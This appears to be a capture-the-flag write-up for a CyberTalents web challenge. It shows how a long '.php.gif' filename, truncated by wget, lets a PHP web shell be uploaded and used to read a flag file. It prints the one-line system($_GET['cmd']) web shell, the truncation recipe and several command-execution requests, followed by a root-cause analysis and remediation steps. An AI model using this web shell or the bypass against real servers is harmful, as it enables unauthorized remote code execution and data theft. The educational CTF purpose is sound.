# F2Up — CyberTalents Write-up

**Category:** Web Security  
**Difficulty:** Medium  
**Platform:** CyberTalents

---

## 1. Challenge Overview

The challenge provides a web application that accepts an image URL, downloads the remote file on the server, and displays it as a background inside a laptop mockup.

My objective was to investigate the download and filename-validation logic, determine whether it could be bypassed, and retrieve the challenge flag in the authorized lab environment.

> **Note:** The flag and the exact flag filename are intentionally redacted.

## 2. Initial Analysis

The page contained:

- An input labeled **“Type a valid image url”**.
- Image-sizing options (`100%`, `Contain`, `Cover`, and `Unset`).
- A background-color picker.
- A laptop preview area.

I submitted a normal image URL and observed that the application fetched the remote file and stored it under `/images/`.

My observations were:

1. The application expected a URL ending in an image extension such as `.gif`.
2. The server-side download behavior was consistent with the use of `wget`.
3. A URL ending directly in `.php` was rejected by the image-extension validation.
4. The web root contained a file named `wget.php`, which provided another clue about the download implementation.

## 3. Vulnerability Analysis

The weakness was a mismatch between the filename checked by the application and the filename ultimately written by the downloader.

The challenge behavior was consistent with a filename-truncation issue: a long remote filename could be accepted because its original suffix looked like an image extension, while the downloader's saved filename was shortened so that the resulting name ended in `.php`.

For the tested challenge environment, the filename was constructed as:

- 232 filler characters (`X`)
- `.php`
- `.gif`

The complete remote filename is therefore `X` repeated 232 times followed by `.php.gif`. The intended truncation boundary leaves the `.php` portion in the saved filename and removes the trailing `.gif`.

**Important:** Filename-length behavior can vary with the downloader version, options, URL handling, and filesystem. The 236-character boundary is the behavior observed in this challenge environment; it should not be assumed to apply universally.

## 4. Exploitation Steps

### Step 1 — Create the payload

I created a small PHP command-execution payload and gave the remote file a carefully constructed long name. The generator is provided separately:

[`scripts/create_payload.sh`](scripts/create_payload.sh)

The payload source is:

```php
<?php echo system($_GET["cmd"]); ?>
```

This payload is intentionally included as a separate file under `payloads/`.

### Step 2 — Host the file

I hosted the generated file at a location that provided a direct download URL, then copied its raw URL.

The URL format was similar to:

```text
https://raw.githubusercontent.com/<user>/<repo>/<branch>/<path>/<long-filename>.php.gif
```

I replaced the placeholders with the values from my own repository. The URL had to preserve the full filename, including the final `.gif` suffix.

### Step 3 — Submit the URL

I pasted the raw URL into the challenge's image URL field and submitted it.

The application downloaded the remote file. In the tested environment, the saved filename was shortened so that it ended in `.php`.

### Step 4 — Verify the saved file

I checked the `/images/` location and identified the resulting PHP-named file.

```text
http://<challenge-host>/images/<truncated-filename>.php
```
<img width="804" height="247" alt="image" src="https://github.com/user-attachments/assets/ccd8d98d-692c-40c1-a26c-36bc53e8dc1e" />

### Step 5 — Confirm command execution

I requested the uploaded file with a harmless working-directory command:

```text
http://<challenge-host>/images/<truncated-filename>.php?cmd=pwd
```
<img width="804" height="247" alt="image" src="https://github.com/user-attachments/assets/8d54d828-0632-41e5-825d-fd9b54c86cab" />


Observed output:

```text
/var/www/html/images
```

This confirmed that the server was interpreting the uploaded file as PHP and executing the supplied command.

For convenience, `scripts/exploit.sh` accepts the shell URL and a command, URL-encodes the command, and sends the request.

### Step 6 — Locate the flag file

I listed the web root:

```text
?cmd=ls%20-la%20/var/www/html
```
<img width="1442" height="82" alt="image" src="https://github.com/user-attachments/assets/6a2f2b09-5cd0-4ab4-b42b-a208d7d3362e" />


The output revealed a flag file. Its exact name is redacted in this public write-up:

```text
FLAG_<REDACTED>.txt
```

### Step 7 — Read the flag

I read the discovered file from within the authorized challenge environment:

```text
cat /var/www/html/FLAG_<REDACTED>.txt
```

The response contained the challenge flag. **The flag value is intentionally hidden.**

## 5. Final Result

```text
FLAG: REDACTED
```

## 6. Technical Analysis

### Why the attack worked

- **Extension-only validation:** The application accepted the original URL because its filename ended in `.gif`.
- **Filename transformation:** The downloader saved a shortened filename in the tested environment, changing the effective extension.
- **Executable upload directory:** PHP execution was enabled for files stored under `/images/`.
- **Insufficient content validation:** The application did not adequately verify that the downloaded content was actually an image.

### Root cause

The application trusted a user-controlled filename suffix before downloading the file, but did not verify the final saved filename or content after the downloader processed it. The mismatch allowed a file intended to be treated as an image to be saved with a PHP extension in an executable web directory.

## 7. Remediation

To prevent this class of issue:

1. Generate a random server-side filename instead of trusting a remote filename.
2. Validate the downloaded content using an image parser and appropriate MIME/content checks; do not rely only on the URL suffix.
3. Avoid passing user-controlled URLs or filenames directly to shell commands.
4. If a downloader is required, use a safe API and explicitly control the output filename.
5. Enforce file-size, filename-length, redirect, and destination restrictions.
6. Store uploaded files outside the web root where possible.
7. Disable script execution in upload directories.
8. Restrict outbound requests to reduce server-side request forgery (SSRF) risks.


---

**Disclaimer:** This write-up and its scripts are intended for the CyberTalents challenge or another environment where I have explicit authorization to test. Do not use the payload against systems without permission.
